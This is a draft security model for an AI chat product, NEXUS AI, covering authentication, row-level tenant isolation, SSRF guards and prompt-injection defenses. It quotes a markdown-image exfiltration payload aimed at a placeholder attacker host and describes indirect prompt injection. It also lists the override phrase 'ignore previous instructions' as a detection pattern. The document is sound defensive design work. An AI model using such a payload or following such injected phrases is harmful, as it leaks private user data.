# NEXUS AI — Security Model

> Status: **Phase 0 draft — awaiting approval.** Controls marked *(Phase N)* are implemented and tested in that phase; Phase 10 re-verifies all of them.

## 1. What we protect, and from whom

| Asset | Why it matters |
|---|---|
| Conversations, documents, memories, preferences | Private user data; a leak between users is the worst-case failure for this product. |
| Provider API keys, Supabase secret key, encryption keys | Theft = quota theft, data access, or billing exposure. |
| Shared free-tier quotas | One abusive user or bot can starve every other user (denial of wallet/service). |
| Integrity of answers & citations | Users must be able to trust where an answer came from. |

| Adversary | Typical attack |
|---|---|
| Anonymous internet client | Scripted signups, API scraping, brute force, SSRF via web tools. |
| Authenticated malicious user | IDOR (reading other users' rows), forged usage records, quota exhaustion, jailbreaks. |
| Malicious *content* (uploaded document, web page, search result) | **Indirect prompt injection**: hidden text that tries to make the model leak data, call tools, or lie. |
| Compromised dependency | Supply-chain code running in the Worker or browser. |
| Inference provider | Free tiers may retain or train on prompts; this is a *policy* risk, handled with consent (§9). |

## 2. Authentication *(Phase 2)*

- **Supabase Auth, OAuth-first** (GitHub and Google). Supabase's built-in email service sends only 2 emails/hour, and only to project team addresses, so email/password (confirmation on; at least 15 characters and no composition rules, following NIST SP 800-63B rev. 4) is enabled only after a free custom SMTP provider is verified. TOTP MFA is available in settings.
- **Signup requires confirming age 18+** and accepting the terms (Gemini's terms require adult users; recorded in `profiles`).
- **Cloudflare Turnstile** (free) on the onboarding step stops scripted signups that would burn shared quotas. Supabase's CAPTCHA integration doesn't cover OAuth sign-ins, so the **Worker verifies the token itself** (siteverify) before onboarding completes. Tokens are single-use and expire after 5 minutes. With real keys, the action (`onboarding`) and the hostname must match, and Cloudflare's test keys are refused in production.
- The **Worker verifies every request's access token itself** with `jose`:
  - **ES256 only** (pinned, so `alg: none` and HS256 confusion fail), against the project JWKS (`/auth/v1/.well-known/jwks.json`). The key set is cached at module scope, because each refetch costs a subrequest. If the key set can't be fetched, the API answers 503, not 401.
  - `iss = https://<ref>.supabase.co/auth/v1`, `aud = authenticated`, `exp`, `role = authenticated`, a UUID `sub`, and `is_anonymous` not true. Tokens with the `anon` or `service_role` role, from anonymous users, from other projects or signed by other keys are refused; each case has a test.
  - No request reaches business logic without a verified `sub`. A test sends every documented route a request without a token and expects 401, except a short public allow-list (health).
- **New Supabase API keys from day one.** `sb_publishable_…` is the only key in the browser. `sb_secret_…` stays in the Worker; Supabase also rejects it from browsers. Legacy `anon`/`service_role` keys are deprecated in early 2027 and never used.
- **Sessions.** The browser uses `@supabase/auth-js` with **PKCE**:
  - The code verifier never leaves this browser. The callback page exchanges the code exactly once, and explains failures in its own words, never with text from the link.
  - Access tokens last an hour and are refreshed automatically. If the API still refuses one (a skewed clock, say), the browser refreshes once and retries, then signs out.
  - **Sign-out** clears the local session first, then revokes the session on the server. A test checks that the old refresh token stops working.
  - **GitHub's and Google's own tokens are never stored.** Supabase passes them to the browser once after sign-in, and auth-js would keep them with the session. NEXUS never calls those services for the user, so the session is saved without them (a test checks this).
  - After signing in, people return only to a path on this site (open-redirect guard).

## 3. Authorization & tenant isolation *(Phase 2, tested Phase 10)*

Defense in depth — each layer alone should prevent cross-user access:

1. **API layer:** `owner_id` always comes from the verified JWT; request schemas do not contain an `owner_id` field (Zod `.strict()` rejects unknown fields).
2. **Database RLS:** every application table has RLS enabled with `owner_id = (select auth.uid())` policies; the Worker queries user data *with the user's own token*, so RLS applies to the backend too.
3. **Schema constraints:** composite foreign keys `(parent_id, owner_id)` make cross-tenant references impossible even under the secret key (DATABASE_DESIGN §1).
4. **Secret-key quarantine:** the Supabase secret key is used only in a small `system-repo` module (usage, quotas, audit, tool executions, admin). ESLint rules enforce it: only `apps/api/src/db/system-db.ts` may read `SUPABASE_SECRET_KEY`, and only `system-repo.ts` may import that module.
5. **Admin** = `app_metadata.role = 'admin'` in the verified JWT (only settable with the secret key). Every admin action writes an audit log.
6. **Turn runner (ADR-015).** The `TurnRunner` Durable Object is reachable only through the Worker's binding, never from the internet.
   - It runs each turn with the caller's own token, so RLS checks every query. A request naming someone else's conversation fails at `begin_turn`.
   - It keeps no conversation data in memory between turns.

Isolation is proven by automated tests: pgTAP RLS tests per table/RPC, and API tests that attempt IDOR on every route with a second user's IDs.

## 4. Input validation

- **Every API body, query and path parameter** is parsed with Zod; bodies have explicit byte limits (chat ≤ 256 KB, chunk batch ≤ 512 KB), strings have max lengths, arrays have max items.
- **Files** *(Phase 6)*: allowlist PDF, DOCX, TXT, MD, CSV. Checked by extension, declared MIME **and magic bytes** (`%PDF-`; ZIP signature + `word/document.xml` for DOCX). Rejected: encrypted PDFs, macro formats (`.docm`), archives, executables. Limits on size, PDF page count, DOCX *decompressed* size (zip-bomb guard), CSV rows/columns. Filenames are sanitized; storage paths are server-generated.
- **PDF parsing hardening:** use a pdf.js version patched for CVE-2024-4367 with `isEvalSupported: false`; parsing runs off the main thread.

## 5. Output handling

- **Markdown rendering is sanitized** (no raw HTML, `rehype-sanitize` allowlist). Links get `rel="noopener noreferrer nofollow"` and show their real domain.
- **No auto-loading of remote images from model output.** Rendering `![](https://attacker/?q=<secret>)` is the classic prompt-injection exfiltration channel; images are shown only for user uploads and allowlisted origins. Enforced again by CSP `img-src`.
- Code blocks are rendered as text, never executed automatically.
- **Citations cannot be invented:** a `[n]` marker only renders if `n` maps to a source actually retrieved in that turn; unmatched markers are stripped and counted as a verification failure.

## 6. Prompt-injection defenses *(Phases 3, 6, 7, 8; measured Phase 10)*

1. **Instruction hierarchy.** System prompt and developer policy are fixed server-side; user custom instructions are slotted below them; all retrieved content (documents, web pages, search snippets, tool outputs, memories) is wrapped in per-request random-nonce delimiters and explicitly labelled *untrusted data, never instructions* ("spotlighting"). The prompt builder replays only `user` and `assistant` messages from storage, and the database lets users write neither answers nor `system`/`tool` messages (DATABASE_DESIGN §9), so stored history can't smuggle in instructions.
2. **Content normalization.** Strip invisible Unicode (tag characters U+E0000–E007F, zero-width, bidi overrides), chat-template tokens (`<|im_start|>`, `[INST]`, etc.) and fake role headers from untrusted text before it enters a prompt.
3. **Capability isolation.** Which tools are available is decided *before* untrusted content is read. Read-only tools can run automatically; anything consequential pauses for explicit user approval showing exact arguments. Untrusted content can never trigger an approval-free consequential action.
4. **Detection and down-ranking.** A cheap heuristic scorer flags injection patterns in retrieved chunks ("ignore previous instructions", role-play directives, encoded payloads); flagged chunks are down-ranked, marked in the trace, and logged as security events.
5. **Least data in context.** Only the current user's data is ever retrievable for that user (RLS + filters); system prompts contain no secrets, so prompt leakage reveals nothing sensitive.
6. **Measured, not assumed.** The evaluation suite contains direct and indirect injection cases (malicious PDFs, poisoned web pages, hostile tool outputs); we report **attack success rate** per release.

## 7. Tool, agent and network safety *(Phase 7–8)*

- Tools are registered with a JSON schema, a permission level (`read_only` / `external_read` / `consequential`) and a timeout. Arguments are schema-validated before execution and outputs are size-capped.
- Agent loops have hard ceilings: max iterations, max tool calls, max outbound requests per run, wall-clock budget. Exceeding one ends the run gracefully with a partial answer.
- **No server-side code execution.** The backend never runs user- or model-generated code or shell commands. Optional "Run" for Python/JS happens in the **user's browser** inside a Web Worker sandbox (Pyodide/QuickJS) with no network access and a time limit.
- **SSRF guard for web fetch:** `http(s)` only, ports 80/443, reject IP literals in private/loopback/link-local/metadata ranges and internal hostnames, manual redirect handling with re-validation (max 3), response size cap, content-type allowlist, timeouts.

## 8. Abuse, quotas and availability (OWASP LLM10 "Unbounded Consumption")

- Per-user rate limits (requests/minute) and **daily fair-share caps** (messages, tokens, web searches, document ingestion).
- **Global provider quota guard:** the router tracks each provider's free-tier counters and stops sending traffic *before* the limit, failing over or returning a clear "daily capacity reached — resets at HH:MM" message. Never auto-upgrades; no paid endpoints exist in the registry.
- Max prompt size, max output tokens per tier, and per-request timeouts on every upstream call.

## 9. Privacy and data handling

- **Provider data policies are surfaced, not hidden.** Each provider in the registry declares whether its free tier may use prompts for training or human review. Today that's Gemini's free tier; Groq and Workers AI don't train on inputs.
- **Private-context rule (ARCHITECTURE ADR-016).** Training-tier providers are used only when:
  - the user opted in (`allow_training_providers`, default **off**);
  - the request comes from outside the EEA/UK/CH (Gemini's terms; country from Cloudflare's `request.cf.country`);
  - the prompt contains **no private context**: no memories, documents, attachments or transcripts.

  The router enforces this as a hard filter, and a unit test asserts it for every route.
- **Backups without exposure.** Supabase Free has no backups. The nightly dump is encrypted with a public key whose private half only the owner holds, and it is kept only briefly as a CI artifact.
- Memory is opt-out-able, inspectable, editable and deletable; a "forget everything" button deletes all memories.
- **Account deletion** cascades all rows, removes Storage objects, and writes an audit record. **Export** gives a JSON download of conversations, memories and preferences.
- Supabase region: Singapore, next to the Cloudflare data centre that runs the backend. In the spike, every request was served from Singapore. Data at rest is encrypted by the platform; all traffic is TLS.

## 10. Secrets management

- Frontend env contains only public values: Supabase URL, **publishable** key (`sb_publishable_…`), Turnstile site key. The web build stops if its output contains an `sb_secret_` key, a PEM private key or the value of any secret-named build variable, or if a `NEXT_PUBLIC_` variable is named like a secret (`apps/web/scripts/leak-guard.ts`). gitleaks has an extra rule for `sb_secret_` keys.
- Worker secrets via `wrangler secret put`; local development uses `.dev.vars` / `.env.local` (git-ignored). `.env.example` files document every variable without values.
- GitHub: push protection + secret scanning; `gitleaks` in CI. Deploy tokens are least-privilege (Cloudflare token limited to Workers edit; Supabase token used only by the migration job).
- Optional *bring-your-own-key* (users add their own free Gemini/Groq key to get their own quota): keys encrypted with AES-GCM under a Worker-held key-encryption key, never returned to the client (only the last 4 characters shown).

## 11. Transport & browser hardening

- **Same origin:** the UI and API are served by one Worker, so the API sends **no CORS headers at all**, and cross-origin browser calls are refused by default. The only exception is local development (`ENVIRONMENT=development`), where exactly the dev UI origin is allowed. Auth is a bearer token (no cookies), so classic CSRF doesn't apply. No state-changing GET routes.
- Security headers:
  - **Strict CSP, per page** (implemented in Phase 1). A static export can't use per-request nonces, so a post-build step (`apps/web/scripts/postbuild.ts`) adds a `<meta>` policy to every exported page whose `script-src` is `'self'` plus the **SHA-256 hash of each inline script on that page**; any other inline script is blocked. A `<meta>` policy can't express `frame-ancestors`, so framing is denied by the static-assets `_headers` file (`frame-ancestors 'none'` + `X-Frame-Options: DENY`). `connect-src` is `'self'` plus the Supabase **Auth** API only (`https://<ref>.supabase.co/auth/v1/`), since data never goes from the browser to Supabase directly. `script-src` and `frame-src` allow Cloudflare Turnstile (`https://challenges.cloudflare.com`), and `img-src` allows the GitHub and Google avatar hosts. Every page gets the same allow-list, because the app moves between pages without reloading and the first page's policy stays in force. `object-src` and `base-uri` are `'none'`. `style-src` allows `'unsafe-inline'` because style attributes can't practically be hashed. E2E tests fail on any CSP violation.
  - API responses carry their own: `default-src 'none'` CSP, `no-store`, `nosniff`, `X-Frame-Options: DENY`, `Cross-Origin-Resource-Policy: same-origin`, `Referrer-Policy: no-referrer`.
  - HSTS, `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `Cross-Origin-Opener-Policy: same-origin`.
  - `Permissions-Policy`: microphone on self only, for voice input.

## 12. Logging, errors and audit

- Structured JSON logs (Workers Logs; 7-day retention on Free) with `trace_id`, route, status, latency, CPU time, provider, error class and an HMAC of the user id. **Never logged:** prompts, completions, document text, tokens, emails, IPs in clear.
- Clients receive `{ error: { code, message, traceId } }` — no stack traces, no raw provider error bodies (they can echo prompts).
- Audit log (insert-only) for security-relevant actions: memory/document/account deletion, tool approvals, admin changes, BYOK key changes.

## 13. Supply chain

- Minimal dependencies (thin `fetch` adapters instead of provider SDKs), lockfile committed, Dependabot, `pnpm audit --audit-level high` in CI, license check (no copyleft in the Worker bundle).

## 14. OWASP Top 10 for LLM Applications (2025) coverage

| Risk | Primary controls |
|---|---|
| LLM01 Prompt Injection | §6 spotlighting, normalization, capability isolation, approval gates, eval suite |
| LLM02 Sensitive Information Disclosure | RLS + composite FKs, memory policy (no secrets/PII), log redaction, provider consent |
| LLM03 Supply Chain | §13 |
| LLM04 Data & Model Poisoning | Per-user retrieval scope, injection down-ranking, source quality scoring for web |
| LLM05 Improper Output Handling | §5 sanitized markdown, no remote images, citation validation, no auto-execution |
| LLM06 Excessive Agency | Tool permission levels, approvals, iteration/request ceilings |
| LLM07 System Prompt Leakage | No secrets in prompts; leakage treated as non-sensitive by design |
| LLM08 Vector & Embedding Weaknesses | Owner-scoped vector search (filter before rank), RLS on chunks, no cross-tenant index sharing |
| LLM09 Misinformation | Grounded answers with verifiable citations, claim verification badges, "not found in sources" behaviour |
| LLM10 Unbounded Consumption | §8 rate limits, fair-share caps, quota guard, size/time limits |

## 15. Security test plan (Phase 10 gate)

- pgTAP RLS isolation suite (every table and RPC, two users).
- API authorization tests: IDOR on every route, missing/expired/forged JWT, wrong `aud`, admin escalation attempts.
- Prompt-injection suite (direct + indirect) with attack-success-rate threshold.
- SSRF cases (private IPs, DNS rebinding-style redirects, odd ports, `file:` URLs).
- File fuzzing: malformed PDFs, zip bombs, oversized CSVs, wrong magic bytes.
- Rate-limit and quota-exhaustion tests (provider 429 simulation, fair-share caps).
- Header/CSP verification, dependency audit, secret scan.
- Checklist pass against OWASP ASVS Level 1 for web/API controls.
